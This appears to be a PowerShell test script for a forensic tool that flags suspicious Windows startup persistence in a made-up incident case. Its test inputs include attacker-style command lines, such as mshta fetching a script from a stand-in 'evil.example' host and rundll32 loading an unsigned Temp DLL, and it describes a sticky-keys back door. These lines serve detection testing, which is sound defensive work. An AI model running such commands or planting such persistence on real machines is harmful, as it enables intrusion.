$ErrorActionPreference='Stop'
Set-StrictMode -Version 2.0
function global:ConvertFrom-Json { param([Parameter(ValueFromPipeline=$true)]$InputObject) begin{$b=New-Object Text.StringBuilder} process{[void]$b.AppendLine([string]$InputObject)} end{ Microsoft.PowerShell.Utility\ConvertFrom-Json -InputObject $b.ToString() -NoEnumerate } }
# Runs on a fresh temporary drive folder with the made-up Northwind trace run. Args: app folder, fixtures\northwind folder.
$app=$(if($args.Count -ge 1){$args[0]}else{Join-Path $PSScriptRoot '../pkg60/RAR60'});$fx=$(if($args.Count -ge 2){$args[1]}elseif(Test-Path -LiteralPath (Join-Path $PSScriptRoot '../../fixtures/northwind')){Join-Path $PSScriptRoot '../../fixtures/northwind'}else{Join-Path $PSScriptRoot '../fixtures/northwind'})
if(-not $env:TC_PYTHON -and -not $IsWindows){$env:TC_PYTHON='/usr/bin/python3'}
$env:RAR_DATA=Join-Path ([IO.Path]::GetTempPath()) ('tcpe-'+[guid]::NewGuid());[void](New-Item -ItemType Directory -Path $env:RAR_DATA)
function Get-UiProp {param($O,[string]$N,$D=$null) if($null -ne $O -and $O.PSObject.Properties[$N]){return $O.$N};return $D}
. (Join-Path $app 'V72-Cases.ps1')
$cfgp=Get-TcItConfigPath;$keep=$null;if(Test-Path -LiteralPath $cfgp){$keep=[IO.File]::ReadAllText($cfgp);Remove-Item -LiteralPath $cfgp}
$fail=0; function Check([bool]$ok,[string]$what){ if($ok){"ok   $what"}else{"FAIL $what";$script:fail++} }
try{
# rules on their own
$r=Get-TcPeReasons ([pscustomobject]@{Cat='run';Name='x';Cmd='"C:\Users\u\AppData\Roaming\svchost.exe"';Target='C:\Users\u\AppData\Roaming\svchost.exe';Exists=$true;Signer='';SignStatus='NotSigned';ArgFile='';ArgSignStatus='';Extra=$null})
Check (@($r.Strong | Where-Object {$_ -like 'Named like a Windows program*'}).Count -eq 1 -and @($r.Strong | Where-Object {$_ -like 'Not signed and runs from*'}).Count -eq 1) 'Windows look-alike in AppData: two strong reasons'
$r=Get-TcPeReasons ([pscustomobject]@{Cat='run';Name='x';Cmd='C:\Program Files\Vendor\tool.exe';Target='C:\Program Files\Vendor\tool.exe';Exists=$true;Signer='';SignStatus='NotSigned';ArgFile='';ArgSignStatus='';Extra=$null})
Check (@($r.Strong).Count -eq 0 -and @($r.Weak)[0] -eq 'Not signed by anyone') 'unsigned in Program Files: weak only'
$r=Get-TcPeReasons ([pscustomobject]@{Cat='task';Name='\Updater';Cmd='"C:\Windows\System32\mshta.exe" https://evil.example/a.hta';Target='C:\Windows\System32\mshta.exe';Exists=$true;Signer='Microsoft Windows';SignStatus='Valid';ArgFile='';ArgSignStatus='';Extra=$null})
Check (@($r.Strong | Where-Object {$_ -like 'mshta*'}).Count -eq 1) 'mshta from the web flagged even though mshta is Microsoft-signed'
$r=Get-TcPeReasons ([pscustomobject]@{Cat='winlogon';Name='Shell';Cmd='explorer.exe, C:\ProgramData\x.exe';Target='explorer.exe';Exists=$true;Signer='Microsoft Windows';SignStatus='Valid';ArgFile='';ArgSignStatus='';Extra=$null})
Check (@($r.Strong | Where-Object {$_ -like 'Not the Windows default*'}).Count -eq 1) 'Winlogon Shell with an extra program flagged'
$r=Get-TcPeReasons ([pscustomobject]@{Cat='run';Name='x';Cmd='rundll32.exe "C:\Users\u\AppData\Local\Temp\a.dll",Start';Target='C:\Windows\System32\rundll32.exe';Exists=$true;Signer='Microsoft Windows';SignStatus='Valid';ArgFile=(Get-TcPeArgFile 'rundll32.exe "C:\Users\u\AppData\Local\Temp\a.dll",Start');ArgSignStatus='NotSigned';Extra=$null})
Check (@($r.Strong | Where-Object {$_ -like 'Not signed and runs from*'}).Count -eq 1) 'rundll32 loading an unsigned DLL from Temp: judged by the DLL, not rundll32'
Check ((Get-TcPeTarget '"C:\Program Files\A B\x.exe" -arg') -eq 'C:\Program Files\A B\x.exe' -and (Get-TcPeTarget 'C:\Program Files\A B\x.exe /s') -eq 'C:\Program Files\A B\x.exe') 'program path read from quoted and unquoted command lines'
# a case with the fixture run
[void](Invoke-UiCaseNewClient ([pscustomobject]@{Name='Northwind Shelters'}))
[void](Invoke-UiItSave ([pscustomobject]@{Name='Northwind MSP';MakeDefault=$true;Tools=@([pscustomobject]@{App='screenconnect';Values=[pscustomobject]@{RelayHost='instance-example-relay.screenconnect.com';Thumbprint='5f2c0a1b9e8d7c6b'}})}))
[void](Invoke-UiCaseNewMatter ([pscustomobject]@{ClientId='Northwind-Shelters';Name='Wire fraud';PeriodStart='2026-11-02';PeriodEnd='2026-11-05';TimeZone='Eastern Standard Time';AuthBy='Owner';AuthHow='Signed engagement letter';Scope='Office computers'}))
$ms=(Get-TcMatterDirs)[0].Name
[void](Invoke-UiCaseNewCase ([pscustomobject]@{Matter=$ms;Name='WORKSTATION-01';Kind='Computer';Computer='WORKSTATION-01';Custodian='Sam Example';Owner='The client company';ConsentBasis='Custodian consented in writing'}))
$oc=Get-TcOpenCase
function J0{ return ((Get-UiPersistence ([pscustomobject]@{Matter=$ms;Case=$oc.Case})).Json | ConvertFrom-Json) }
Check ([bool](J0).NoRun) 'no trace run yet: the screen says so'
$rd=Join-Path $oc.CaseObj.Path 'runs\20261125-1349_WORKSTATION-01'
Copy-Item -LiteralPath (Join-Path $fx 'trace-run') -Destination $rd -Recurse
$m=J0;$its=@($m.Items)
function I([string]$n){ return @($its | Where-Object {$_.Name -eq $n})[0] }
Check ($its.Count -eq 16 -and -not $m.Legacy) ('all 16 startup items read from persistence.json: '+$its.Count)
$a=I 'OneDriveUpdate';Check ($a.Status -eq 'review' -and @($a.Why | Where-Object {$_ -like 'Named like a Windows program (svchost.exe)*'}).Count -eq 1 -and @($a.Why)[-1] -eq 'First seen during the incident window') 'svchost.exe in AppData: needs review, in the window'
Check ($a.When -eq '2026-11-02T16:15') 'first seen shown in case time (Eastern)'
$a=I '\Microsoft\Windows\Maintenance\SysCheck';Check ($a.Status -eq 'review' -and @($a.Why | Where-Object {$_ -like 'Runs encoded PowerShell in a hidden window'}).Count -eq 1 -and @($a.Why | Where-Object {$_ -like 'Placed under \Microsoft\*'}).Count -eq 1 -and @($a.Why | Where-Object {$_ -eq 'Task is marked hidden'}).Count -eq 1) 'fake Microsoft task with encoded PowerShell: three reasons'
$a=I 'sethc.exe -> Debugger';Check ($a.Status -eq 'review' -and @($a.Why | Where-Object {$_ -like '*sign-in screen*'}).Count -eq 1) 'sticky-keys back door flagged even though cmd.exe is Microsoft-signed'
$a=I 'ScreenConnect Client (9b17aa00bb110c44)';Check ($a.Status -eq 'notyours' -and @($a.Why)[0] -like 'Same product as your IT*') 'attacker ScreenConnect service: not your instance'
$a=I 'ScreenConnect Client (5f2c0a1b9e8d7c6b)';Check ($a.Status -eq 'yours' -and $a.Profile -eq 'Northwind MSP') 'our ScreenConnect service: your IT'
$a=I 'PDF Helper (Chrome)';Check ($a.Status -eq 'review' -and @($a.Why).Count -eq 3) 'extension outside the web store that reads every site: needs review'
Check ((I 'Adobe Acrobat (Edge)').Status -eq 'known' -and (I 'Adobe Acrobat Update').Status -eq 'known') 'store extension and Adobe-signed updater: known vendor'
Check ((@(@('SecurityHealth','Print Spooler','Userinit','Shell','\Microsoft\Windows\Defrag\ScheduledDefrag','Print monitor: Local Port','Microsoft Teams.lnk') | ForEach-Object {(I $_).Status} | Where-Object {$_ -ne 'microsoft'})).Count -eq 0) 'Windows defaults and Microsoft-signed items: Microsoft'
$k=I 'Security Packages: kerberos';Check ($k.Status -eq 'microsoft' -and $k.Signer -eq 'Windows default') 'default LSA package shown as a Windows default'
Check (@($its | Where-Object {@('review','notyours') -contains $_.Status}).Count -eq 5) 'five items need review (as in the mockup)'
Check ($m.Checked.wmi -like 'No WMI*' -and $m.Checked.bits -like 'Could not be read: Access is denied*') 'empty and failed categories explained'
$rec=$m.Recs.((I 'OneDriveUpdate').Rec);Check ($rec.Title -eq 'Run and RunOnce keys' -and @($rec.Rows | Where-Object {$_[0] -eq 'Source' -and $_[1] -like 'runs\20261125-1349_WORKSTATION-01\persistence.json (SHA-256 *'}).Count -eq 1) 'raw record points to the preserved file and its hash'
# findings can cite startup items
$cands=@(Get-TcCaseRecordCandidates $oc.CaseObj $ms '' 1000 | Where-Object {$_.Kind -eq 'Startup item'})
Check ($cands.Count -eq 5) ('startup items needing review offered to findings: '+$cands.Count)
$f=(Invoke-UiFindingSave ([pscustomobject]@{Matter=$ms;Case=$oc.Case;Statement='A back door was set on the sign-in screen.';Status='Supported';Why='IFEO debugger for sethc.exe';For=@(@($cands | Where-Object {$_.What -like 'sethc*'})[0].Ref)})).Json | ConvertFrom-Json
Check (@($f.Findings | Where-Object {$_.Status -eq 'Supported' -and @($_.Records)[0].Kind -eq 'Startup item'}).Count -eq 1) 'a finding supported by a startup item'
# an older run without persistence.json
Remove-Item -LiteralPath (Join-Path $rd 'persistence.json')
$m=J0;Check ($m.Legacy -and @($m.Items | Where-Object {$_.Cat -eq 'svc'}).Count -ge 1 -and $m.Checked.ifeo -like 'Not collected by this older trace*') 'older trace: services from inventory.json, other places marked not collected'
$sc=@($m.Items | Where-Object {$_.Name -like 'ScreenConnect Client (9b17*'})[0];Check ($null -ne $sc -and $sc.Status -eq 'notyours') 'older trace still spots the attacker ScreenConnect'
if($env:TC_DUMP){Copy-Item -LiteralPath (Join-Path $fx 'trace-run\persistence.json') -Destination (Join-Path $rd 'persistence.json');[IO.File]::WriteAllText($env:TC_DUMP,(Get-UiPersistence ([pscustomobject]@{Matter=$ms;Case=$oc.Case})).Json)}
}finally{
  [void](Invoke-UiCaseClose)
  if($null -ne $keep){[IO.File]::WriteAllText($cfgp,$keep)}else{Remove-Item -LiteralPath $cfgp -Force -ErrorAction SilentlyContinue}
  Remove-Item -LiteralPath $env:RAR_DATA -Recurse -Force -ErrorAction SilentlyContinue
}
"$fail failure(s)";if($fail){exit 1}
